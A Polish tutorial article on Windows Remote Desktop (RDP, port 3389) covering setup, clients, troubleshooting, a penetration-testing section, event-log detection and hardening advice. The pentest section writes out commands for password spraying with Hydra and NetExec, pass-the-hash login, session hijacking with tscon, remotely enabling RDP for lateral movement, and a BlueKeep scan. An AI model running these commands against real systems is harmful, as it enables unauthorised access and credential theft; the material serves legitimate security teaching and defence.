---
title: "RDP, port 3389: co to jest, jak działa i jak chronić"
description: RDP to Pulpit zdalny systemu Windows na porcie 3389. Dowiedz się, jak go włączyć, połączyć się z PC, Maca i Linuksa, sprawdzić go i zabezpieczyć.
image: /porta-3389-rdp.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - rdp
  - bluekeep
slug: rdp
keyword: rdp
ai_label: translated
---
RDP (Remote Desktop Protocol) to protokół, dzięki któremu obsługujesz komputer z Windows zdalnie, przez port 3389. Tutaj go włączysz, połączysz się z nim z dowolnego systemu, zobaczysz, jak atakuje się go w teście penetracyjnym, i dowiesz się, jak go porządnie zabezpieczyć.

## Co to jest RDP i do czego służy

RDP to skrót od **Remote Desktop Protocol**, protokołu Microsoftu do pracy na komputerze z daleka. Widzisz jego ekran, ruszasz myszą i otwierasz programy, jakbyś siedział przed nim. W Windows ta funkcja nazywa się **Pulpit zdalny**.

Korzystają z niego technicy, żeby zarządzać serwerami, a osoby pracujące z domu, żeby wejść na komputer w biurze. Właśnie dlatego interesuje też atakujących: z poprawnym hasłem dostają pełny pulpit.

![Połączenie RDP przechodzi przez port 3389](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUd8OzaiBrb21wdXRlciB8IFpkYWxueSBrb21wdXRlciZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCDFu8SFZGFuaWUgbmEgcG9yY2llIDMzODkmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUHl0YSBvIG5henfEmSB1xbx5dGtvd25pa2EgaSBoYXPFgm8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgS2xhd2lhdHVyYSBpIG15c3omcXVvdDssICZxdW90OzIgJmd0OyAxIHwgT2JyYXogZWtyYW51JnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjM5MyIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjE0OS4xNjYiIHk9Ijg5IiB3aWR0aD0iMjYxLjY2OCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gxbvEhWRhbmllIG5hIHBvcmNpZSAzMzg5PC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9Ijk5LjQ3NSIgeT0iMTYyIiB3aWR0aD0iMzYxLjA1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBQeXRhIG8gbmF6d8SZIHXFvHl0a293bmlrYSBpIGhhc8WCbzwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjExIiB4Mj0iMTUwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNzIuODU2IiB5PSIyMzUiIHdpZHRoPSIyMTQuMjg5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBLbGF3aWF0dXJhIGkgbXlzejwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjg0IiB4Mj0iNDEwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxOTMuMDc5IiB5PSIzMDgiIHdpZHRoPSIxNzMuODQzIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzMwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBPYnJheiBla3JhbnU8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjM1NyIgeDI9IjE1MCIgeTI9IjM1NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlR3w7NqIGtvbXB1dGVyPC90ZXh0PgogIDxyZWN0IHg9IjI4OCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQxNCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+WmRhbG55IGtvbXB1dGVyPC90ZXh0Pgo8L3N2Zz4K)

## Port RDP: 3389 TCP i UDP

Domyślny port to **3389**. TCP otwiera połączenie i wystarczy samo. UDP, jeśli jest dostępny, sprawia, że obraz jest płynniejszy.

W internecie wielu administratorów przenosi go na inny numer, na przykład port 33389: ogranicza to szum botów, ale skaner i tak go znajdzie.

## Jak włączyć RDP w Windows 11 i 10

Komputer, do którego chcesz się połączyć, musi mieć **Windows Pro** albo wersję dla firm. Ten, z którego się łączysz, może mieć dowolną edycję, nawet Home.

1. Otwórz **Ustawienia → System → Pulpit zdalny**.
2. Włącz opcję i kliknij **Potwierdź**.
3. Zapisz nazwę komputera, która pojawia się na stronie.
4. Wybierz, którzy użytkownicy mogą się logować. Administratorzy mogą to robić od razu.

> Nie otwieraj portu 3389 w routerze domowym, żeby dostać się do komputera z zewnątrz. Najpierw użyj VPN, potem Pulpitu zdalnego.

### RDP Wrapper na Windows Home: warto?

**RDP Wrapper** to nieoficjalny program, który próbuje włączyć Pulpit zdalny w edycjach Home. Nie polecam: ostatnia wersja pochodzi z 2017 roku, może przestać działać po aktualizacji Windows, a niektóre antywirusy go usuwają. Lepiej przejść na Windows Pro albo użyć innego programu do zdalnego sterowania.

## Jak łączyć się przez RDP z Windows, Maca i Linuksa

| Skąd się łączysz | Czego użyć |
| --- | --- |
| Windows | **Połączenie pulpitu zdalnego**, już zainstalowane: szukaj `mstsc` |
| Mac, iPhone i iPad | **Windows App** od Microsoftu |
| Android | **Remote Desktop** od Microsoftu |
| Linux | FreeRDP albo Remmina |

Na Windows możesz to uruchomić także z terminala. Jeśli port jest inny, podaj go po dwukropku:

```bash
# Komputer z Windows (potrzebny Windows Pro)
mstsc /v:192.168.56.20
# Port inny niż 3389
mstsc /v:192.168.56.20:3390
```

Na Linuksie, z FreeRDP:

```bash
# Kali i Ubuntu
sudo apt install freerdp2-x11
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /cert:tofu
```

`/cert:tofu` przy pierwszym połączeniu akceptuje certyfikat i ostrzeże, jeśli później się zmieni. W poradnikach często znajdziesz `/cert:ignore`: usuwa każde ostrzeżenie, więc używaj go tylko w laboratorium.

### Darmowe programy do RDP

| Program | Do czego służy |
| --- | --- |
| **Remote Desktop Connection Manager** | Od Microsoftu, dla Windows: porządkuje wiele serwerów |
| **Remmina** | W Linuksie otwiera RDP, VNC i SSH z jednego okna |
| **Apache Guacamole** | Otwiera RDP w przeglądarce, przez twój serwer |
| **Chrome Remote Desktop** | Od Google'a, i **nie używa RDP** ani portu 3389. Wygodny też z telefonu i na Windows Home |

**Ctrl+Alt+Del** działa na twoim komputerze, nie na zdalnym. Z Windows, wewnątrz sesji, naciśnij **Ctrl+Alt+End**.

### RDP na Ubuntu: połączenie z komputerem z Linuksem

Działa też w drugą stronę: możesz wejść przez RDP na komputer z Linuksem. Zainstaluj serwer **xrdp** poleceniem `sudo apt install xrdp`; potrzebujesz już działającego środowiska graficznego. Potem łączysz się z Windows jak z każdym innym PC.

### Przesyłanie plików przez RDP

Najszybciej kopiować i wklejać. Przy dużych plikach podłącz folder z twojego komputera: w sesji pojawi się jako dysk.

```bash
# Podłącza lokalny folder tools: w sesji pojawia się jako dysk
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /drive:tools,/home/kali/tools +clipboard
```

W Windows to samo znajdziesz w **Pokaż opcje → Zasoby lokalne → Więcej → Dyski**. Rób tak tylko z komputerami, którym ufasz: ktoś, kto kontroluje zdalny, może odczytać podłączony folder.

## Zmiana portu RDP

Najpierw sprawdź, jaki numer jest używany, w PowerShellu jako administrator:

```bash
Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber'
```

Potem wybierz nowy i otwórz go w zaporze:

```bash
$port = 3390
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber' -Value $port
New-NetFirewallRule -DisplayName 'RDP TCP 3390' -Direction Inbound -Protocol TCP -LocalPort $port -Action Allow
New-NetFirewallRule -DisplayName 'RDP UDP 3390' -Direction Inbound -Protocol UDP -LocalPort $port -Action Allow
```

Uruchom ponownie komputer i łącz się, dopisując port. Zmiana numeru **nie jest zabezpieczeniem**: służy tylko do tego, żeby dostawać mniej automatycznych prób logowania.

## Pliki RDP: co to jest i kiedy są niebezpieczne

Plik `.rdp` zawiera ustawienia połączenia: adres, użytkownika, ekran, dyski do udostępnienia. Dwuklik i się łączysz.

To też sztuczka stosowana w phishingu. Dostajesz plik `.rdp` mailem, otwierasz go, a twój komputer łączy się z serwerem atakującego, **udostępniając dyski i schowek**. Od kwietnia 2026 Windows pokazuje okno ostrzeżenia i pozostawia udostępnianie wyłączone: włączaj tylko te, których potrzebujesz.

Jeśli rozsyłasz pliki sam, podpisz je. Pierwsze polecenie sprawdza podpis, drugie zapisuje go w pliku:

```bash
rdpsign /sha256 CERTIFICATE_THUMBPRINT /l office.rdp
rdpsign /sha256 CERTIFICATE_THUMBPRINT office.rdp
```

Podpis mówi, kto stworzył plik. Nie mówi, że serwer jest bezpieczny.

## RDP, VNC, RDS i VPN: różnice

| Nazwa | Czym jest | Kiedy się przydaje |
| --- | --- | --- |
| **RDP** | Protokół Microsoftu do pracy na zdalnym PC | Praca na Windows |
| **RDS** | Funkcje Windows Server, które dają pulpit i programy wielu osobom. Używa RDP | Firmy z wieloma użytkownikami |
| VNC | Pokazuje ekran prawie każdego systemu | Pomoc osobie siedzącej przy komputerze |
| **VPN** | Łączy twój komputer z siecią, a nie z ekranem | Dostęp do biura przed użyciem RDP |

## RDP nie działa: co sprawdzić

Na zdalnym komputerze, w wierszu poleceń jako administrator:

```bash
# 0 = pulpit zdalny włączony, 1 = wyłączony
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
# Wiersz rdp-tcp musi nasłuchiwać
qwinsta
# Który proces używa portu
netstat -ano | findstr ":3389"
```

| Problem | Prawdopodobna przyczyna | Co zrobić |
| --- | --- | --- |
| Przekroczony limit czasu połączenia | Zapora, wyłączony PC albo zły adres | Sprawdź, czy port odpowiada z tej samej sieci |
| Błąd `0x204` z Maca lub telefonu | Zdalny PC nie odpowiada | Sprawdź, czy Pulpit zdalny jest włączony i czy zapora go przepuszcza |
| `fDenyTSConnections` wraca do 1 | Zasada grupy go nadpisuje | Zmień zasadę, nie rejestr |
| `rdp-tcp` nie nasłuchuje | Usługa TermService jest zatrzymana | Uruchom ją ponownie |
| Hasło odrzucone | Użytkownik bez uprawnień albo puste hasło | Dodaj go do użytkowników Pulpitu zdalnego |

## RDP w teście penetracyjnym: port 3389

Pierwszy krok to ustalić, co stoi za portem i jakie metody logowania akceptuje:

```bash
nmap -Pn -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info 192.168.56.20
```

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server xrdp
| rdp-enum-encryption: 
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server
```

To wynik z naszego testowego serwera z Linuksem. **NLA** (uwierzytelnianie przed pulpitem) jest, ale jest też **Native RDP**, stara metoda: ten serwer akceptuje oba. Jeśli widzisz tylko CredSSP, NLA jest obowiązkowe. Na Windows skrypt `rdp-ntlm-info` może odczytać nazwę komputera, domenę i wersję, bez hasła.

### Testowanie haseł bez dawania się oszukać

W laboratorium daliśmy narzędziu Hydra trzy hasła dla użytkownika `prova`. Prawidłowe było tylko trzecie.

```bash
hydra -t 1 -l prova -P passwords.txt rdp://192.168.56.20
```

```text
[WARNING] the rdp module is experimental. Please test, report - and if possible, fix.
[3389][rdp] host: 127.0.0.1   login: prova   password: sbagliata1
1 of 1 target successfully completed, 1 valid password found
```

Hydra wskazała jako poprawne `sbagliata1`, które było **błędne**. Jej moduł RDP jest eksperymentalny i z tym serwerem się myli. Prosta zasada: wynik liczy się dopiero po prawdziwym zalogowaniu.

W domenie Windows warto testować **jedno hasło na wielu użytkownikach**, żeby nie blokować kont:

```bash
# Jedno hasło dla wielu użytkowników
nxc rdp 192.168.56.0/24 -u users.txt -p 'Spring2027!' --continue-on-success
# Znane pary: pierwszy wiersz z pierwszym
nxc rdp 192.168.56.0/24 -u users.txt -p passwords.txt --no-bruteforce
```

Najpierw zapytaj o regułę blokady kont: po ilu błędach następuje i na jak długo. Gdy znajdziesz ważne dane logowania, NetExec może zapisać zrzut ekranu jako dowód:

```bash
# Ekran po zalogowaniu
nxc rdp 192.168.56.20 -u alice -p 'Spring2027!' --screenshot --screentime 5
```

### Logowanie za pomocą hasha: Restricted Admin

Zwykle RDP wymaga prawdziwego hasła. Jeśli na komputerze jest włączony tryb **Restricted Admin**, wystarczy hash NTLM administratora. To pass the hash z pulpitem:

```bash
xfreerdp /v:192.168.56.20 /u:administrator /pth:8846f7eaee8fb117ad06bdd830b7586c
```

Jeśli tryb jest wyłączony, a masz już inny dostęp z uprawnieniami administratora, do zmiany jest ta wartość. Zgłoś to w raporcie i przywróć ją na koniec:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD
```

### RDP hijacking: przejęcie cudzej sesji

Kto zamknie okno bez wylogowania, zostawia sesję otwartą. Z uprawnieniami **SYSTEM** możesz ją przejąć **bez jego hasła**:

```bash
# Kto jest połączony i z jakim ID
query session
# Jako SYSTEM: przenosi sesję 2 do twojej
tscon 2 /dest:rdp-tcp#5
```

Jeśli na tej liście jest administrator domeny, masz drogę do całej sieci. Jego dane logowania mogą nadal być w pamięci, skąd odczyta je Mimikatz.

### Zapisane dane logowania i zapomniane pliki

Po zalogowaniu sprawdź, co użytkownik zapisał:

```bash
# Dane logowania zapisane przez użytkownika
cmdkey /list
# Pliki połączeń w folderach użytkowników
dir C:\Users\*.rdp /s /b
```

`cmdkey` pokazuje nazwy serwerów i użytkowników, nie hasła. Mówi jednak, dokąd iść dalej.

### BlueKeep: sprawdzanie CVE-2019-0708

**BlueKeep** pozwala wykonać kod bez hasła. Dotyczy niezaktualizowanych Windows XP, Vista, 7, Server 2003, 2008 i 2008 R2. Windows 8, Server 2012 i późniejsze nie są podatne. Ten moduł tylko sprawdza:

```bash
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS 192.168.56.20
run
```

Zatrzymaj się na sprawdzeniu. Exploit może zablokować serwer niebieskim ekranem: uruchamiaj go tylko wtedy, gdy klient zlecił to na piśmie.

### Dotarcie do RDP wewnątrz sieci

Często port 3389 jest zamknięty z zewnątrz, a otwarty wewnątrz. Jeśli masz dostęp [SSH](/pl/artykuly/ssh/) do maszyny pośredniej, utwórz tunel:

```bash
ssh -L 13389:10.10.20.5:3389 alice@192.168.56.10
xfreerdp /v:127.0.0.1:13389 /u:bob
```

Stamtąd zaczyna się ruch boczny: przechodzi się z komputera na komputer z poprawnymi danymi logowania. Jeśli masz terminal administratora, ale RDP jest wyłączony, te polecenia go włączą:

```bash
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="@FirewallAPI.dll,-28752" new enable=Yes
```

To zmiana bardzo widoczna. Jeśli wystarczy ci terminal, WinRM robi mniej hałasu.

### Sticky Keys: tylne drzwi na ekranie logowania

Po pięciokrotnym naciśnięciu Shift Windows uruchamia `sethc.exe`. Ktoś, kto już jest administratorem, może sprawić, że zamiast niego uruchomi się wiersz poleceń z uprawnieniami SYSTEM, przed logowaniem. To znany sposób na **powrót później**. Sprawdź, czy ktoś tak zrobił:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"
```

Jeśli pojawi się wartość `Debugger`, ktoś przekierował ten program. Sprawdź też, czy `sethc.exe` to nadal plik podpisany przez Microsoft.

## Rozpoznawanie ataku RDP w logach

| Zdarzenie | Co oznacza | Kiedy się martwić |
| --- | --- | --- |
| **4624** typ 10 | Udane logowanie przez Pulpit zdalny | Nietypowy czas lub adres |
| **4625** | Nieudane logowanie | Wiele błędów w kilka minut. Przy NLA może się pojawić typ 3 |
| **4778** | Sesja wznowiona | Ponowne połączenie bez nowego logowania |
| **4779** | Sesja rozłączona | Przydatne do odtworzenia czasu |

```bash
# Udane logowania RDP: czas, użytkownik, adres logującego się
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 2000 |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}
# Nieudane logowania zliczone według adresu
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 2000 |
  Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending
```

Najwyraźniejszy sygnał to sekwencja: wiele **4625** z tego samego adresu, a potem udane **4624**. Dziennik Terminal Services zapisuje też połączenia i rozłączenia:

```bash
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' -MaxEvents 20 |
  Select-Object TimeCreated, Id, Message
```

## Jak się bronić: zabezpieczanie RDP

- **Nigdy nie wystawiaj portu 3389 do internetu.** Idź przez VPN albo bramę Pulpitu zdalnego.
- **Drugi składnik** (MFA) przy każdym logowaniu z zewnątrz.
- **NLA obowiązkowe**, żeby pulpit otwierał się dopiero po zalogowaniu.
- **Mało użytkowników** w grupie Remote Desktop Users. Sprawdzaj to co miesiąc.
- **Blokada kont** po kilku błędach i różne hasła dla każdego lokalnego administratora.
- **Automatyczne zamykanie rozłączonych sesji** po krótkim czasie: to powstrzymuje kradzież sesji.
- **Zapora**: port odpowiada tylko adresom osób, które administrują.
- **Zainstalowane aktualizacje** i RDP wyłączony tam, gdzie nie jest potrzebny.

Kto administruje serwerami, powinien łączyć się z **Remote Credential Guard**: `mstsc /remoteGuard`. Dane logowania zostają na twoim PC, więc przejęty serwer nie może ich ukraść. Działa na bazie Kerberos, czyli wewnątrz domeny.

## Najczęściej zadawane pytania

**Czy RDP jest bezpieczne?** Tak, w chronionej i zaktualizowanej sieci, z NLA i drugim składnikiem. Wystawiony w internecie z samym hasłem jest jednym z ulubionych celów.

**Czy RDP to VPN?** Nie. RDP pozwala użyć jednego komputera, a VPN łączy z siecią. Często używa się ich razem.

**Czy RDP używa TCP czy UDP?** Obu, na porcie 3389. TCP jest niezbędne, UDP poprawia płynność.

**Czy osoba przy komputerze widzi, co robię?** Zazwyczaj nie: na Windows do użytku osobistego lokalny ekran blokuje się, gdy jesteś połączony.

**Czy istnieje darmowe RDP?** Pulpit zdalny jest w Windows Pro. Nie ufaj stronom rozdającym „free RDP”: to cudze serwery, a ich właściciel może widzieć hasła i pliki.

## Źródła

- [Microsoft: używanie Pulpitu zdalnego](https://support.microsoft.com/en-us/windows/how-to-use-remote-desktop-5fe128d5-8fb1-7a23-3b8a-41e636865e8c)
- [Microsoft: zmiana portu Pulpitu zdalnego](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/change-listening-port)
- [Microsoft: rozwiązywanie problemów z Pulpitem zdalnym](https://learn.microsoft.com/en-us/troubleshoot/windows-server/remote/rdp-error-general-troubleshooting)
